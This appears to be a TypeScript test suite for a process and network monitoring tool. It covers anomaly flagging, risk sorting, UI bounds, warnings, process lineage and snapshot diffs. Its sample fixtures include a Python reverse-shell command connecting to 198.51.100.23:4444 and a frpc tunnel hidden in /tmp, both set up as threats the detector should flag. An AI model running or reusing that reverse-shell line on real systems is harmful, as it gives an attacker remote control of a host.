import assert from 'node:assert/strict';
import test from 'node:test';

import {
  analyzeProcessList,
  type ProcessIdentification,
} from '../../lib/process/processSignatures.ts';
import {
  DEFAULT_PROCESS_TAG_RULES,
  compileProcessTagRules,
  matchProcessTags,
  type ProcessTagRule,
} from '../../lib/process/processTagRules.ts';
import type { PortEntry, ProcessEntry } from '../../types.ts';
import {
  buildSoftwareDrilldownFilterReset,
  clampInspectorHeight,
  clampSplitRatio,
  computeSnapshotDiff,
  countAnomalousProcesses,
  describeCollectionWarning,
  describeProcessState,
  isAnomalousProcess,
  nextTableRowIndex,
  portDiffKey,
  resolveProcessLineage,
  resolveSelectedPidForSnapshot,
  sortPorts,
  sortProcesses,
} from './procNetState.ts';

const SAMPLE_PROCESSES: ProcessEntry[] = [
  {
    pid: 628,
    ppid: 1,
    name: 'falcon-sensor',
    user: 'root',
    state: 'S',
    command: '/opt/CrowdStrike/falcon-sensor --cid=9f3a21b8',
    port_count: 1,
  },
  {
    pid: 1102,
    ppid: 1,
    name: 'nginx',
    user: 'root',
    state: 'S',
    command: 'nginx: master process /usr/sbin/nginx',
    port_count: 2,
  },
  {
    pid: 2488,
    ppid: 1,
    name: 'frpc',
    user: 'svc',
    state: 'S',
    command: '/tmp/.cache/frpc -c /tmp/.cache/frpc.ini',
    port_count: 1,
  },
  {
    pid: 2711,
    ppid: 1842,
    name: 'python3',
    user: 'tomcat',
    state: 'R',
    command:
      "python3 -c import socket,subprocess,os;s=socket.socket();s.connect(('198.51.100.23',4444));os.dup2(s.fileno(),0)",
    port_count: 1,
  },
];

const SAMPLE_PORTS: PortEntry[] = [
  {
    id: 'p1',
    protocol: 'tcp',
    local_addr: '0.0.0.0',
    local_port: 22,
    remote_addr: '0.0.0.0',
    remote_port: 0,
    state: 'LISTEN',
    pid: 412,
    process: 'sshd',
  },
  {
    id: 'p2',
    protocol: 'tcp6',
    local_addr: '::',
    local_port: 8443,
    remote_addr: '::',
    remote_port: 0,
    state: 'LISTEN',
    pid: 1842,
    process: 'java',
  },
  {
    id: 'p3',
    protocol: 'tcp',
    local_addr: '10.24.18.42',
    local_port: 58490,
    remote_addr: '198.51.100.23',
    remote_port: 4444,
    state: 'ESTABLISHED',
    pid: 2711,
    process: 'python3',
  },
];

test('isAnomalousProcess includes both heuristic anomalies and suspicious tag hits without HIDS', () => {
  const compiled = compileProcessTagRules([...DEFAULT_PROCESS_TAG_RULES]);
  const { identifications } = analyzeProcessList(SAMPLE_PROCESSES, 'linux');
  const identByPid = new Map<number, ProcessIdentification>();
  const tagsByPid = new Map<number, ProcessTagRule[]>();

  for (let i = 0; i < SAMPLE_PROCESSES.length; i++) {
    const proc = SAMPLE_PROCESSES[i];
    identByPid.set(proc.pid, identifications[i]);
    tagsByPid.set(proc.pid, matchProcessTags(proc, compiled));
  }

  assert.equal(isAnomalousProcess(identByPid.get(628), tagsByPid.get(628)), false);
  assert.equal(isAnomalousProcess(identByPid.get(1102), tagsByPid.get(1102)), false);
  assert.equal(isAnomalousProcess(identByPid.get(2488), tagsByPid.get(2488)), true);
  assert.equal(isAnomalousProcess(identByPid.get(2711), tagsByPid.get(2711)), true);
  assert.equal(countAnomalousProcesses(SAMPLE_PROCESSES, identByPid, tagsByPid), 2);
});

test('sortProcesses surfaces suspicious threats first in risk mode and sorts columns deterministically', () => {
  const compiled = compileProcessTagRules([...DEFAULT_PROCESS_TAG_RULES]);
  const { identifications } = analyzeProcessList(SAMPLE_PROCESSES, 'linux');
  const identByPid = new Map<number, ProcessIdentification>();
  const tagsByPid = new Map<number, ProcessTagRule[]>();

  for (let i = 0; i < SAMPLE_PROCESSES.length; i++) {
    const proc = SAMPLE_PROCESSES[i];
    identByPid.set(proc.pid, identifications[i]);
    tagsByPid.set(proc.pid, matchProcessTags(proc, compiled));
  }

  const byRisk = sortProcesses(SAMPLE_PROCESSES, {
    sortKey: 'risk',
    sortDir: 'asc',
    identByPid,
    tagsByPid,
  });
  assert.equal(byRisk[0].pid, 2711);
  // Anomalous processes (python3 suspicious + frpc /tmp heuristic) always sort ahead of HIDS and benign services.
  assert.deepEqual(
    byRisk.map((p) => p.pid),
    [2711, 2488, 628, 1102]
  );

  const byPortsDesc = sortProcesses(SAMPLE_PROCESSES, {
    sortKey: 'ports',
    sortDir: 'desc',
    identByPid,
    tagsByPid,
  });
  assert.equal(byPortsDesc[0].pid, 1102);

  const byPidDesc = sortProcesses(SAMPLE_PROCESSES, {
    sortKey: 'pid',
    sortDir: 'desc',
    identByPid,
    tagsByPid,
  });
  assert.deepEqual(
    byPidDesc.map((p) => p.pid),
    [2711, 2488, 1102, 628]
  );
});

test('sortPorts pins siteEndpointPort in default mode and honors explicit column sorts', () => {
  const defaultPinned = sortPorts(SAMPLE_PORTS, 'default', 'asc', 8443);
  assert.equal(defaultPinned[0].local_port, 8443);

  const byLocalAsc = sortPorts(SAMPLE_PORTS, 'local', 'asc', 8443);
  assert.deepEqual(
    byLocalAsc.map((p) => p.local_port),
    [22, 8443, 58490]
  );

  const byStateAsc = sortPorts(SAMPLE_PORTS, 'state', 'asc', 8443);
  assert.equal(byStateAsc[0].state, 'ESTABLISHED');
});

test('clampSplitRatio and clampInspectorHeight enforce safe drag bounds', () => {
  assert.equal(clampSplitRatio(10), 30);
  assert.equal(clampSplitRatio(85), 70);
  assert.equal(clampSplitRatio(52.4), 52);
  assert.equal(clampSplitRatio(Number.NaN), 52);

  assert.equal(clampInspectorHeight(60), 120);
  assert.equal(clampInspectorHeight(900), 420);
  assert.equal(clampInspectorHeight(260), 260);
  assert.equal(clampInspectorHeight(300, 200), 200);
  assert.equal(clampInspectorHeight(Number.NaN), 220);
});

test('resolveSelectedPidForSnapshot retains selection only when PID and name still match', () => {
  assert.deepEqual(resolveSelectedPidForSnapshot(2488, SAMPLE_PROCESSES, SAMPLE_PROCESSES), {
    selectedPid: 2488,
    resetLinkedFilters: false,
  });

  assert.deepEqual(
    resolveSelectedPidForSnapshot(2711, SAMPLE_PROCESSES, SAMPLE_PROCESSES.slice(0, 2)),
    {
      selectedPid: null,
      resetLinkedFilters: true,
    }
  );

  assert.deepEqual(
    resolveSelectedPidForSnapshot(2711, SAMPLE_PROCESSES, [
      { ...SAMPLE_PROCESSES[3], name: 'bash' },
    ]),
    {
      selectedPid: null,
      resetLinkedFilters: true,
    }
  );

  assert.deepEqual(resolveSelectedPidForSnapshot(2488, SAMPLE_PROCESSES, []), {
    selectedPid: null,
    resetLinkedFilters: true,
  });

  assert.deepEqual(resolveSelectedPidForSnapshot(null, SAMPLE_PROCESSES, SAMPLE_PROCESSES), {
    selectedPid: null,
    resetLinkedFilters: false,
  });
});

test('nextTableRowIndex computes bounded indices for keyboard navigation', () => {
  assert.equal(nextTableRowIndex(0, 'ArrowDown', 4), 1);
  assert.equal(nextTableRowIndex(3, 'ArrowDown', 4), 3);
  assert.equal(nextTableRowIndex(2, 'ArrowUp', 4), 1);
  assert.equal(nextTableRowIndex(0, 'ArrowUp', 4), 0);
  assert.equal(nextTableRowIndex(2, 'Home', 4), 0);
  assert.equal(nextTableRowIndex(1, 'End', 4), 3);
  assert.equal(nextTableRowIndex(1, 'Enter', 4), null);
  assert.equal(nextTableRowIndex(0, 'ArrowDown', 0), null);
});

test('buildSoftwareDrilldownFilterReset clears conflicting filters', () => {
  assert.deepEqual(buildSoftwareDrilldownFilterReset('nginx'), {
    procQuery: 'nginx',
    onlyWithPorts: false,
    onlyAnomalous: false,
    selectedTagId: null,
    filterProcByLinked: false,
  });
});

test('describeCollectionWarning maps internal warning codes while preserving verbatim raw text', () => {
  const fakeT = ((key: string, params?: Record<string, string | number>) =>
    params ? `${key}:${JSON.stringify(params)}` : key) as never;

  const partialPidSkipped = describeCollectionWarning(
    'partial_pid_visibility: non-root socket inode lookup skipped 2 kernel sockets',
    fakeT,
    0
  );
  assert.equal(partialPidSkipped.title, 'procnet.warn_partial_pid_title');
  assert.equal(partialPidSkipped.guidance, 'procnet.warn_partial_pid_hint_skipped');
  assert.equal(partialPidSkipped.hasUnknownPidAction, false);
  assert.equal(
    partialPidSkipped.raw,
    'partial_pid_visibility: non-root socket inode lookup skipped 2 kernel sockets'
  );

  const partialPidWithUnknown = describeCollectionWarning(
    'partial_pid_visibility: non-root socket inode lookup skipped 2 kernel sockets',
    fakeT,
    3
  );
  assert.equal(
    partialPidWithUnknown.guidance,
    'procnet.warn_partial_pid_hint_with_unknown:{"count":3}'
  );
  assert.equal(partialPidWithUnknown.hasUnknownPidAction, true);

  const timeout = describeCollectionWarning('exec timeout after 8000ms', fakeT);
  assert.equal(timeout.title, 'procnet.warn_timeout_title');

  const procWarn = describeCollectionWarning('proc: /proc/123 unreadable', fakeT);
  assert.equal(procWarn.title, 'procnet.warn_proc_title');

  const netWarn = describeCollectionWarning('net: ip6 table unavailable', fakeT);
  assert.equal(netWarn.title, 'procnet.warn_net_title');

  const fallback = describeCollectionWarning('custom runtime notice', fakeT);
  assert.equal(fallback.title, 'procnet.warn_generic_title');
});

test('describeProcessState resolves kernel process state codes with fallback', () => {
  const fakeT = ((key: string, params?: Record<string, string | number>) =>
    params ? `${key}:${JSON.stringify(params)}` : key) as never;

  assert.equal(describeProcessState('R', fakeT), 'procnet.proc_state_r');
  assert.equal(describeProcessState('S+', fakeT), 'procnet.proc_state_s');
  assert.equal(describeProcessState('D', fakeT), 'procnet.proc_state_d');
  assert.equal(describeProcessState('Z', fakeT), 'procnet.proc_state_z');
  assert.equal(describeProcessState('T', fakeT), 'procnet.proc_state_t');
  assert.equal(describeProcessState('I', fakeT), 'procnet.proc_state_i');
  assert.equal(describeProcessState('X', fakeT), 'procnet.proc_state_unknown:{"state":"X"}');
});

test('resolveProcessLineage identifies parent and sorted children without self-cycles', () => {
  const withParent: ProcessEntry[] = [
    {
      pid: 1842,
      ppid: 1,
      name: 'java',
      user: 'tomcat',
      state: 'S',
      command: '/usr/bin/java -jar tomcat.jar',
      port_count: 2,
    },
    ...SAMPLE_PROCESSES,
    {
      pid: 2700,
      ppid: 1842,
      name: 'sh',
      user: 'tomcat',
      state: 'S',
      command: '/bin/sh',
      port_count: 0,
    },
  ];

  const pyLineage = resolveProcessLineage(2711, withParent);
  assert.equal(pyLineage.parent?.pid, 1842);
  assert.equal(pyLineage.parent?.name, 'java');
  assert.deepEqual(pyLineage.children, []);

  const javaLineage = resolveProcessLineage(1842, withParent);
  assert.equal(javaLineage.parent, null);
  assert.deepEqual(
    javaLineage.children.map((c) => c.pid),
    [2700, 2711]
  );
});

test('computeSnapshotDiff identifies newly spawned, renamed, and exited processes and ports', () => {
  const prevProcs = SAMPLE_PROCESSES.slice(0, 2);
  const currProcs = [SAMPLE_PROCESSES[0], SAMPLE_PROCESSES[2], SAMPLE_PROCESSES[3]];
  const prevPorts = SAMPLE_PORTS.slice(0, 2);
  const currPorts = [SAMPLE_PORTS[0], SAMPLE_PORTS[2]];

  const diff = computeSnapshotDiff(currProcs, currPorts, prevProcs, prevPorts);
  assert.deepEqual(
    [...diff.addedProcessPids].sort((a, b) => a - b),
    [2488, 2711]
  );
  assert.deepEqual(
    diff.exitedProcesses.map((p) => p.pid),
    [1102]
  );
  assert.equal(diff.addedPortKeys.has(portDiffKey(SAMPLE_PORTS[2])), true);
  assert.equal(diff.addedPortKeys.has(portDiffKey(SAMPLE_PORTS[0])), false);
  assert.deepEqual(
    diff.exitedPorts.map((p) => p.local_port),
    [8443]
  );
});
